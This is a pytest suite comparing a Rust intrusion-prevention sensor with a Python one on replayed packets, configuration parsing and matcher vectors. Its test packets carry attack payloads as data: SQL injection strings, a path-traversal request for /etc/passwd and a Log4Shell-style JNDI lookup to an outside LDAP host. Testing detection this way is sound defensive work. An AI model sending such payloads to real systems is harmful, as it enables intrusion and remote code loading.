"""The Rust sensor (ipsd) against the Python one.

Skipped when ipsd is not built (`cargo build --release` in IPS/ipsd, or set
IPSD_BIN). CI builds it first, so there the comparison always runs.

Three contracts:
  * replay, one packet at a time (`--no-reassembly`): the same pcap gives the
    same events (src, ports, blockable, and
    every matching rule in order), over hand-made edge packets and every
    rule on every one of its ports;
  * config: the same IPS_* environment gives the same configuration, and
    the same refusal text when it is bad;
  * matcher vectors: ipsd/tests/vectors.json is current for rules.json
    (cargo test holds the Rust matcher to it).
"""
from __future__ import annotations

import json
import os
import subprocess
import sys
from dataclasses import replace
from pathlib import Path

import pytest

from tools import eval_corpus as ec
from tools import export_matcher_vectors
from tools.ips_eval import find_ipsd, read_events

IPS_ROOT = Path(__file__).resolve().parents[1]
RULES = IPS_ROOT / "Configurations" / "rules.json"
IPSD = find_ipsd()

needs_ipsd = pytest.mark.skipif(IPSD is None, reason="ipsd not built (cargo build --release in IPS/ipsd)")


def _clean_env(**extra: str) -> dict:
    env = {k: v for k, v in os.environ.items()
           if not k.startswith("IPS_") and k not in ("SOC_INGEST_HOST", "SOC_INGEST_PORT")}
    env.update(extra)
    return env


def _python_events(pcap: Path, out: Path, env: dict) -> list[dict]:
    subprocess.run([sys.executable, "-m", "tools.ips_eval", "run", "--pcap", str(pcap),
                    "--events", str(out)], cwd=IPS_ROOT, env=env, check=True,
                   capture_output=True)
    return read_events(out)


def _rust_events(pcap: Path, out: Path, env: dict, follow: bool = False) -> list[dict]:
    """One packet at a time, as the Python sensor works, or as `ipsd run` does."""
    subprocess.run([str(IPSD), "replay", "--pcap", str(pcap), "--events", str(out),
                    "--rules", str(RULES), *([] if follow else ["--no-reassembly"])], cwd=IPS_ROOT, env=env, check=True,
                   capture_output=True)
    return read_events(out)


def _edge_packets() -> list:
    from scapy.all import ICMP, IP, TCP, UDP, Ether, IPv6, IPv6ExtHdrFragment, Raw, fragment6

    def eth(p):
        return Ether(src="02:00:00:00:00:01", dst="02:00:00:00:00:02") / p

    c4, s4 = "192.0.2.9", "192.0.2.1"
    c6, s6 = "2001:db8::9", "2001:db8::1"
    sqli = b"GET /?q=1 union select 1 HTTP/1.1\r\n\r\n"
    pkts = [
        eth(IP(src=c4, dst=s4) / TCP(sport=40001, dport=80, flags="PA") / Raw(sqli)),
        eth(IP(src=c4, dst=s4) / TCP(sport=40002, dport=80, flags="S") / Raw(sqli)),       # SYN: not blockable
        eth(IP(src=c4, dst=s4) / TCP(sport=40003, dport=80, flags="P") / Raw(sqli)),       # no ACK
        eth(IP(src=c4, dst=s4) / UDP(sport=40004, dport=80) / Raw(sqli)),                  # UDP: never blockable
        eth(IPv6(src=c6, dst=s6) / TCP(sport=40005, dport=80, flags="PA") / Raw(sqli)),
        eth(IP(src=c4, dst=s4) / TCP(sport=40006, dport=80, flags="PA")),                  # no payload
        eth(IP(src=c4, dst=s4) / ICMP() / Raw(sqli)),                                      # not TCP/UDP
        eth(IP(src=c4, dst=s4) / TCP(sport=40007, dport=8081, flags="PA") / Raw(sqli)),    # no rule on port
        eth(IP(src=c4, dst=s4) / TCP(sport=40008, dport=80, flags="PA")
            / Raw(b"GET /?q=1 uni\xffon sel\xc3ect 1 HTTP/1.1")),                         # invalid UTF-8
        eth(IP(src=c4, dst=s4) / TCP(sport=40009, dport=80, flags="PA")
            / Raw("GET /?q=1 UNION ſELECT HTTP/1.1".encode())),                           # full case fold
        eth(IP(src=c4, dst=s4) / TCP(sport=40010, dport=80, flags="PA")
            / Raw(b"GET /..%2f..%2fetc%2fpasswd?q=1+union+select HTTP/1.1")),             # several rules
        eth(IP(src=c4, dst=s4) / TCP(sport=40011, dport=389, flags="PA")
            / Raw(b"${jndi:ldap://203.0.113.5/a}")),
        # The first piece has the ports and the attack; the second has neither.
        *(eth(f) for f in fragment6(
            IPv6(src=c6, dst=s6) / IPv6ExtHdrFragment() / UDP(sport=40012, dport=80)
            / Raw(sqli + b"x" * 1500), 1280)),
    ]
    for i, p in enumerate(pkts):
        p.time = ec.BASE_TIME + i
    return pkts


@needs_ipsd
@pytest.mark.parametrize("decode", ["1", "0"])
def test_replay_gives_the_same_events(tmp_path, decode):
    from scapy.all import wrpcap

    items = ec.items_from_rules(json.loads(RULES.read_text(encoding="utf-8")))
    ec.assign_addresses(items)
    rules_pcap = tmp_path / "rules.pcap"
    ec.write_pcap(items, rules_pcap)
    edge_pcap = tmp_path / "edge.pcap"
    wrpcap(str(edge_pcap), _edge_packets())

    env = _clean_env(IPS_MODE="alert", IPS_SIEM_EMIT="0", IPS_DECODE_PAYLOADS=decode,
                     IPS_LOG_FILE=str(tmp_path / "ips.log"))
    for pcap in (rules_pcap, edge_pcap):
        py = _python_events(pcap, tmp_path / "py.jsonl", env)
        rs = _rust_events(pcap, tmp_path / "rs.jsonl", env)
        assert py, f"{pcap.name}: Python inspected nothing; the comparison would be empty"
        assert rs == py


@needs_ipsd
def test_following_connections_adds_only_what_is_split(tmp_path):
    """Every rule on every port, whole and cut at each place in its keyword:
    the same rules, and nothing extra for the whole ones."""
    rules = json.loads(RULES.read_text(encoding="utf-8"))
    whole = ec.items_from_rules(rules)
    cut, uncut = [], []
    for i, pattern in zip(whole, [r["pattern"] for r in rules for _ in r["ports"]]):
        at = i.payload.index(pattern)
        cut += [replace(i, splits=[k]) for k in range(at + 1, at + len(pattern))]
        uncut += [i] * (len(pattern) - 1)
    env = _clean_env(IPS_MODE="alert", IPS_SIEM_EMIT="0", IPS_LOG_FILE=str(tmp_path / "l"))
    pcap, hits = tmp_path / "p.pcap", {}
    ec.assign_addresses(whole)
    ec.write_pcap(whole, pcap)
    alone = _rust_events(pcap, tmp_path / "a.jsonl", env)
    assert alone and _rust_events(pcap, tmp_path / "f.jsonl", env, follow=True) == alone
    want = {e["src_port"]: set(e["rules"]) for e in alone}
    ec.assign_addresses(cut)
    ec.write_pcap(cut, pcap)
    for e in _rust_events(pcap, tmp_path / "c.jsonl", env, follow=True):
        if e["rules"]:
            hits.setdefault(e["src_port"], []).append(set(e["rules"]))
    for i, w in zip(cut, uncut):
        got = hits.get(i.src_port, [])
        assert got and set().union(*got) == want[w.src_port], (i.payload, i.splits, got)


@needs_ipsd
def test_edge_packets_are_what_the_sensor_should_see(tmp_path):
    """Not only equal: right. Guards against both engines drifting together."""
    from scapy.all import wrpcap

    pcap = tmp_path / "edge.pcap"
    wrpcap(str(pcap), _edge_packets())
    env = _clean_env(IPS_MODE="alert", IPS_SIEM_EMIT="0", IPS_LOG_FILE=str(tmp_path / "l"))
    by_port = {e["src_port"]: e for e in _rust_events(pcap, tmp_path / "rs.jsonl", env)}
    assert by_port[40001]["blockable"] and by_port[40001]["rules"]
    assert not by_port[40002]["blockable"] and not by_port[40003]["blockable"]
    assert not by_port[40004]["blockable"] and by_port[40004]["rules"]
    assert by_port[40005]["src_ip"] == "2001:db8::9" and by_port[40005]["rules"]
    assert 40006 not in by_port                     # no payload, not inspected
    assert by_port[40007]["rules"] == []            # inspected, no rule on 8081
    assert by_port[40009]["rules"]                  # ſ folds to s
    assert len(by_port[40010]["rules"]) >= 2
    assert by_port[40012]["rules"]                  # first IPv6 fragment
    assert len(by_port) == 11                       # and nothing made of the second


CONFIG_ENVS = [
    {},
    {"IPS_MODE": " BLOCK ", "IPS_CONFIRM_BLOCK": "yes"},
    {"IPS_MODE": "prevent"},
    {"IPS_ALLOWED_IPS": "198.51.100.0/24, 203.0.113.7,192.0.2.4/255.255.255.0,2001:db8::/32"},
    {"IPS_ALLOWED_IPS": "not-an-ip"},
    {"IPS_HEARTBEAT_SECONDS": "2.5"},
    {"IPS_HEARTBEAT_SECONDS": "-1"},
    {"IPS_HEARTBEAT_SECONDS": "nan"},
    {"IPS_BLOCK_TIMEOUT": "0"},
    {"IPS_BLOCK_TIMEOUT": " 3_600 "},
    {"IPS_BLOCK_MAX": "lots"},
    {"IPS_CONNTRACK_CHECK": "OFF", "IPS_FIREWALL": "ipset"},
    {"IPS_CONNTRACK_CHECK": "maybe"},
    {"IPS_FIREWALL": "nftables"},
    {"IPS_FIREWALL": "pf"},
    {"IPS_BLOCK_TIMEOUT": "2147483"},
    {"IPS_BLOCK_TIMEOUT": "2147484"},
    {"IPS_ALLOWED_IPS": "::ffff:192.0.2.9,::ffff:198.51.100.0/120"},
    {"IPS_NUM_WORKERS": "0"},
    {"IPS_QUEUE_MAXSIZE": "500", "IPS_NUM_WORKERS": "8"},
    {"IPS_DECODE_PAYLOADS": "0", "IPS_SIEM_EMIT": "0"},
    {"IPS_EXTRA_PORTS": "3000,5433:5432"},
    {"IPS_EXTRA_PORTS": "443:80"},
    {"IPS_EXTRA_PORTS": "3000:9999"},
    {"IPS_EXTRA_PORTS": "http"},
    {"IPS_INTERFACE": "eth0", "SOC_INGEST_HOST": "192.0.2.50", "SOC_INGEST_PORT": "6000"},
    {"SOC_INGEST_PORT": "514O"},
    {"SOC_INGEST_PORT": "0"},
    {"SOC_INGEST_PORT": "70000"},
    {"SOC_INGEST_PORT": " 5140"},
    {"SOC_INGEST_PORT": ""},
    {"SOC_INGEST_PORT": "514O", "IPS_SIEM_EMIT": "0"},
]


@needs_ipsd
@pytest.mark.parametrize("extra", CONFIG_ENVS, ids=lambda e: ",".join(e) or "defaults")
def test_config_is_read_the_same_way(tmp_path, extra):
    env = _clean_env(IPS_LOG_FILE=str(tmp_path / "ips.log"), **extra)
    py = subprocess.run([sys.executable, "-m", "tools.config_dump"], cwd=IPS_ROOT, env=env,
                        capture_output=True, text=True)
    rs = subprocess.run([str(IPSD), "config", "--dump", "--rules", str(RULES)], cwd=IPS_ROOT,
                        env=env, capture_output=True, text=True)
    assert json.loads(rs.stdout) == json.loads(py.stdout)
    assert rs.returncode == py.returncode


@needs_ipsd
@pytest.mark.parametrize("action", ["Block", "drop", ""])
def test_an_unknown_action_is_refused_in_the_same_words(tmp_path, action):
    import Configurations.config as config

    bad = tmp_path / "rules.json"
    bad.write_text(json.dumps([{"name": "x", "pattern": "y", "ports": [80], "action": action}]))
    with pytest.raises(RuntimeError) as py:
        config.load_rules(str(bad))
    rs = subprocess.run([str(IPSD), "config", "--dump", "--rules", str(bad)], cwd=IPS_ROOT,
                        env=_clean_env(), capture_output=True, text=True)
    assert rs.returncode == 1
    assert json.loads(rs.stdout)["error"] == str(py.value)


def test_matcher_vectors_are_current():
    """ipsd/tests/vectors.json was generated from today's rules.json."""
    doc = json.loads(export_matcher_vectors.OUT.read_text(encoding="utf-8"))
    assert doc == export_matcher_vectors.build(), \
        "run: python -m tools.export_matcher_vectors (from IPS/)"
